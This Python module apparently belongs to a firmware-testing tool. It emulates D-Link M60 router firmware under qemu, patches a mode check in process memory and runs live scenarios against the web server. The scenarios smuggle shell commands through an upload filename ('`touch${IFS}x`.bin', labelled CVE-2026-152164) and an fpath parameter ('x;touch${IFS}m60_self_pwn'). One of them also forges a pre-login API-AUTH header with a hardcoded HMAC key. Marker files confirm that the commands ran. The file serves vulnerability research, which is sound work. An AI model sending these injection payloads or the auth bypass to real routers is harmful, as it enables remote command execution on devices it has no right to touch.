"""Harness-assisted live scenarios for D-Link M60 A1 1.20.B02.

The M60 qemu image has no /dev/mtd2, so csman's mode field (key 66433) is
empty and the DHMAPI Login action returns
"[Login] is not required in current mode[] for this model".

This adapter is deliberately firmware-scoped and test-harness-only:

* it starts csmanuds and httpd inside a chroot+qemu-aarch64 session;
* it patches sub_3EE50 in the running qemu process to make the mode parser
  return WirelessRouter(64), so the normal DHMAPI Login challenge runs;
* it obtains a pre-login uid Cookie and sends the verified M60 payloads.

Run inside a user+network namespace with br0 192.168.0.1 already configured,
for example::

    unshare -Urn sh -c '
      ip link add br0 type dummy
      ip link set lo up; ip link set br0 up; ip addr add 192.168.0.1/24 dev br0
      python -m mango.dynamic.m60_scenarios --binary .../usr/bin/httpd \
        --rootfs /home/vboxuser/m60-rootfs-extract'

This is not a generic trigger recipe, a stock exploit proof, or an entry in
the Study keep verdict path.  The in-memory patch is recorded with its
guest address and before/after bytes in every result.
"""
from __future__ import annotations

import argparse
import hashlib
import hmac
import json
import os
import re
import subprocess
import time
import urllib.parse
from pathlib import Path

from mango.dynamic import dynamic_runner

TARGET = "D-Link M60 A1 1.20.B02"
BINARY_SHA256 = "a9062879a448dc756ca6319ef6f1432e0b41c83dd693fce4ef369c1f1ad69f9d"

MODE_PATCH_GUEST = 0x3EE50
MODE_PATCH_BEFORE = bytes.fromhex("fd7bb9a941d03bd5")
MODE_PATCH_AFTER = bytes.fromhex("00088052c0035fd6")  # MOV W0,#0x40; RET
MODE_ANCHOR_GUEST = 0xE65A8
MODE_ANCHOR = b"[%s] is not required in current mode"

DHMAPI_LOGIN_BODY = (
    '<?xml version="1.0" encoding="utf-8"?>'
    "<soap:Envelope><soap:Body>"
    "<Login><Action>request</Action><Username>Admin</Username>"
    "<LoginPassword/><Captcha/><SaltHash/></Login>"
    "</soap:Body></soap:Envelope>"
)

FLUPL_RESTORE_FILENAME = "`touch${IFS}x`.bin"
FLUPL_SELF_FILENAME = "x;touch${IFS}m60_self_pwn"


def _verify_binary(binary) -> str:
    actual = hashlib.sha256(Path(binary).read_bytes()).hexdigest()
    if actual != BINARY_SHA256:
        raise ValueError(
            f"binary SHA256 {actual} does not match reviewed M60 httpd "
            f"{BINARY_SHA256}"
        )
    return actual


def _find_qemu_httpd_pids() -> list[int]:
    pids = []
    for name in os.listdir("/proc"):
        if not name.isdigit():
            continue
        try:
            argv = Path(f"/proc/{name}/cmdline").read_bytes().split(bytes([0]))
        except OSError:
            continue
        if (argv and argv[0].decode("latin1").endswith("qemu-aarch64-static")
                and any(part == b"/usr/bin/httpd" for part in argv[1:])):
            pids.append(int(name))
    return pids


def _guest_bias(pid: int) -> int:
    """Find the qemu guest base using the M60 rodata anchor."""
    maps = []
    with open(f"/proc/{pid}/maps", encoding="utf-8") as stream:
        for line in stream:
            fields = line.split()
            start, end = (int(part, 16) for part in fields[0].split("-"))
            maps.append((start, end, fields[1]))
    with open(f"/proc/{pid}/mem", "rb", 0) as memory:
        for start, end, perms in maps:
            if "r" not in perms or end - start > 200 * 1024 * 1024:
                continue
            try:
                memory.seek(start)
                data = memory.read(end - start)
            except OSError:
                continue
            at = data.find(MODE_ANCHOR)
            if at >= 0:
                return start + at - MODE_ANCHOR_GUEST
    raise RuntimeError("could not find M60 guest-memory mode anchor")


def patch_mode(pid: int) -> dict:
    """Patch sub_3EE50 to return WirelessRouter(64); explicit harness only."""
    bias = _guest_bias(pid)
    address = bias + MODE_PATCH_GUEST
    with open(f"/proc/{pid}/mem", "r+b", 0) as memory:
        memory.seek(address)
        before = memory.read(8)
        if before not in (MODE_PATCH_BEFORE, MODE_PATCH_AFTER):
            raise RuntimeError(
                f"unexpected M60 mode-patch bytes at guest {MODE_PATCH_GUEST:#x}: "
                f"{before.hex()}"
            )
        if before == MODE_PATCH_BEFORE:
            memory.seek(address)
            memory.write(MODE_PATCH_AFTER)
            memory.flush()
        memory.seek(address)
        after = memory.read(8)
    if after != MODE_PATCH_AFTER:
        raise RuntimeError("failed to write M60 mode patch")
    return {"kind": "m60_mode_patch", "harness_assisted": True,
            "guest_base": hex(bias), "address": hex(MODE_PATCH_GUEST),
            "before_hex": before.hex(), "after_hex": after.hex(),
            "purpose": "force WirelessRouter(64) so DHMAPI Login runs"}


def _runtime(rootfs: Path) -> dict:
    root = rootfs.resolve()
    qemu = root / "qemu-aarch64-static"
    if not qemu.is_file():
        raise RuntimeError(f"missing qemu inside M60 rootfs: {qemu}")
    for name in ("csman", "usb"):
        (root / "tmp" / name).mkdir(parents=True, exist_ok=True)
    return {"label": "chroot+qemu-aarch64", "exe": "/usr/bin/httpd",
            "args": [], "env": {},
            "prefix": ["/usr/sbin/chroot", str(root), "/qemu-aarch64-static"],
            "cwd": "/"}


def _wait_file(path: Path, timeout: float) -> bool:
    deadline = time.time() + timeout
    while time.time() < deadline:
        if path.exists():
            return True
        time.sleep(0.05)
    return False


class M60HarnessSession:
    """Start one fresh M60 httpd and apply the explicit mode harness."""

    def __init__(self, rootfs, *, host="192.168.0.1", port=80,
                 timeout=8.0, ready_timeout=15.0, log=print):
        self.root = Path(rootfs).resolve()
        self.host = host
        self.port = port
        self.timeout = timeout
        self.ready_timeout = ready_timeout
        self.log = log
        self.session = None
        self.csman = None
        self.patches = []

    def __enter__(self):
        self.start()
        return self

    def __exit__(self, *exc):
        self.stop()
        return False

    def start(self):
        runtime = _runtime(self.root)
        for stale in (self.root / "tmp" / "csman" / "s",
                      self.root / "tmp" / "csman" / "socket_type",
                      self.root / "var" / "run" / "csman.pid"):
            try:
                stale.unlink()
            except OSError:
                pass
        csman_log = subprocess.DEVNULL
        self.csman = subprocess.Popen(
            ["/usr/sbin/chroot", str(self.root), "/qemu-aarch64-static",
             "/usr/sbin/csmanuds", "-p", "/var/run/csman.pid"],
            stdout=csman_log, stderr=subprocess.STDOUT, start_new_session=True)
        if not _wait_file(self.root / "tmp" / "csman" / "s", 5.0):
            self.stop()
            raise RuntimeError("M60 csmanuds socket /tmp/csman/s did not appear")
        self.session = dynamic_runner.ServiceSession(
            runtime, port=self.port, ready_timeout=self.ready_timeout,
            host=self.host, log=self.log)
        if not self.session.start():
            self.stop()
            raise RuntimeError(self.session.error or "M60 httpd did not listen")
        time.sleep(0.3)
        pids = _find_qemu_httpd_pids()
        if not pids:
            self.stop()
            raise RuntimeError("M60 qemu httpd pid not found")
        self.patches = [patch_mode(pid) for pid in pids]
        time.sleep(0.2)
        self.log(f"    [m60-harness] mode patched in pid(s) {pids} (harness-assisted)")
        return self

    def stop(self):
        if self.session is not None:
            try:
                self.session.stop()
            finally:
                self.session = None
        if self.csman is not None:
            try:
                os.killpg(os.getpgid(self.csman.pid), 9)
            except (ProcessLookupError, PermissionError, OSError):
                pass
            # csmanuds daemonizes; make sure the reparented qemu child is gone.
            dynamic_runner._kill_guest("/usr/sbin/csmanuds")
            self.csman = None

    def request(self, request, timeout=None):
        return self.session.request(request, timeout=timeout or self.timeout)

    def login_cookie(self, timeout=None):
        body = DHMAPI_LOGIN_BODY
        result = self.request({
            "method": "POST", "path": "/DHMAPI/",
            "headers": {
                "Host": f"{self.host}:{self.port}",
                "Content-Type": "text/xml; charset=UTF-8",
                "Content-Length": str(len(body.encode())),
                "API-Action": "Login",
                "User-Agent": "Mozilla/5.0",
                "Connection": "close",
            },
            "body": body,
        }, timeout=timeout)
        text = result.get("resp_full") or ""
        cookie = parse_login_cookie(text)
        if not cookie:
            raise RuntimeError(
                "M60 DHMAPI Login did not return a uid Cookie: "
                f"status={result.get('status')} resp={text[:300]!r}"
            )
        return cookie


def parse_login_cookie(xml: str) -> str:
    """Return the 24-char pre-login uid cookie from a DHMAPI Login response."""
    if "<LoginResult>OK</LoginResult>" not in xml:
        return ""
    match = re.search(r"<Cookie>([^<]+)</Cookie>", xml)
    if not match:
        return ""
    cookie = match.group(1).strip()
    return cookie if len(cookie) == 24 else ""


def _without_login_auth(action: str, timestamp: str | None = None) -> str:
    """HMAC-SHA256('withoutloginkey', timestamp+action), as the DHMAPI client."""
    ts = timestamp or str(int(time.time() * 1000) % 2_000_000_000_000)
    digest = hmac.new(b"withoutloginkey", (ts + action).encode(),
                      hashlib.sha256).hexdigest().upper()
    return f"{digest} {ts}"


def _scenario_flupl_restore(session: M60HarnessSession, cookie: str) -> dict:
    marker = session.root / "x"
    try:
        marker.unlink()
    except OSError:
        pass
    boundary = "----m60boundary"
    body = (
        f"--{boundary}\r\n"
        f'Content-Disposition: form-data; name="module"; '
        f'filename="{FLUPL_RESTORE_FILENAME}"\r\n'
        "Content-Type: application/octet-stream\r\n\r\nABC\r\n"
        f"--{boundary}--\r\n"
    )
    result = session.request({
        "method": "POST", "path": "/flupl/restore",
        "headers": {
            "Host": f"{session.host}:{session.port}",
            "Cookie": f"uid={cookie}",
            "Content-Type": f"multipart/form-data; boundary={boundary}",
            "Content-Length": str(len(body.encode())),
            "User-Agent": "Mozilla/5.0", "Connection": "close",
        },
        "body": body,
    })
    hit = marker.is_file()
    return {"scenario": "cve-2026-152164-flupl-restore",
            "cve": "CVE-2026-152164",
            "status": "exec-confirmed" if hit else "no-crash",
            "marker_hit": hit, "marker": str(marker), "passed": hit,
            "http": (result.get("resp") or "").splitlines()[:1],
            "value": FLUPL_RESTORE_FILENAME}


def _scenario_self_fpath(session: M60HarnessSession, cookie: str) -> dict:
    marker = session.root / "m60_self_pwn"
    try:
        marker.unlink()
    except OSError:
        pass
    query = urllib.parse.urlencode({
        "rd": "/", "query_type": "edit",
        "fpath": FLUPL_SELF_FILENAME, "fcontent": "x",
    })
    result = session.request({
        "method": "GET", "path": "/flupl/self?" + query,
        "headers": {
            "Host": f"{session.host}:{session.port}",
            "Cookie": f"uid={cookie}",
            "API-ACTION": "self",
            "API-AUTH": _without_login_auth("self"),
            "User-Agent": "Mozilla/5.0", "Connection": "close",
        },
        "body": "",
    })
    hit = marker.is_file()
    return {"scenario": "sub_367A0-flupl-self-fpath",
            "function": "sub_367A0", "status": "exec-confirmed" if hit else "no-crash",
            "marker_hit": hit, "marker": str(marker), "passed": hit,
            "http": (result.get("resp") or "").splitlines()[:1],
            "value": FLUPL_SELF_FILENAME}


SCENARIOS = {
    "cve-2026-152164": {
        "function": "sub_34C90", "run": _scenario_flupl_restore},
    "sub_367A0": {
        "function": "sub_367A0", "run": _scenario_self_fpath},
}


def run_scenario(name, *, binary, rootfs, host="192.168.0.1", port=80,
                 timeout=8.0, log=print):
    """Run one reviewed M60 live scenario with a fresh harnessed service."""
    if name not in SCENARIOS:
        raise KeyError(name)
    actual_sha = _verify_binary(binary)
    spec = SCENARIOS[name]
    with M60HarnessSession(rootfs, host=host, port=port, timeout=timeout,
                           log=log) as session:
        cookie = session.login_cookie()
        result = spec["run"](session, cookie)
        result["function"] = spec["function"]
        result["harness"] = session.patches
        result["auth"] = {"kind": "dhmapi_login_request_cookie_uid",
                          "cookie_len": len(cookie),
                          "harness_assisted": True}
        result["binary_sha256"] = actual_sha
        result["target"] = TARGET
        return result


def run_all(*, binary, rootfs, host="192.168.0.1", port=80, timeout=8.0, log=print):
    results = {}
    for name in SCENARIOS:
        log(f"[m60-scenario] {name}")
        results[name] = run_scenario(
            name, binary=binary, rootfs=rootfs, host=host, port=port,
            timeout=timeout, log=log)
    return {"schema": "mango-m60-live-scenarios/1",
            "target": TARGET, "binary_sha256": BINARY_SHA256,
            "harness_note": "sub_3EE50 mode patch and pre-login uid session "
                            "are harness-assisted; this is not a stock exploit proof.",
            "all_passed": all(item.get("passed") for item in results.values()),
            "scenarios": results}


def main(argv=None):
    parser = argparse.ArgumentParser(description=__doc__)
    parser.add_argument("--binary", required=True)
    parser.add_argument("--rootfs", required=True)
    parser.add_argument("--host", default="192.168.0.1")
    parser.add_argument("--port", type=int, default=80)
    parser.add_argument("--timeout", type=float, default=8.0)
    parser.add_argument("--scenario", choices=[*SCENARIOS, "all"], default="all")
    args = parser.parse_args(argv)
    if args.scenario == "all":
        result = run_all(binary=args.binary, rootfs=args.rootfs,
                         host=args.host, port=args.port, timeout=args.timeout)
    else:
        result = run_scenario(args.scenario, binary=args.binary,
                              rootfs=args.rootfs, host=args.host,
                              port=args.port, timeout=args.timeout)
    print(json.dumps(result, ensure_ascii=False, indent=2))
    if args.scenario == "all":
        return 0 if result["all_passed"] else 1
    return 0 if result.get("passed") else 1


if __name__ == "__main__":
    raise SystemExit(main())
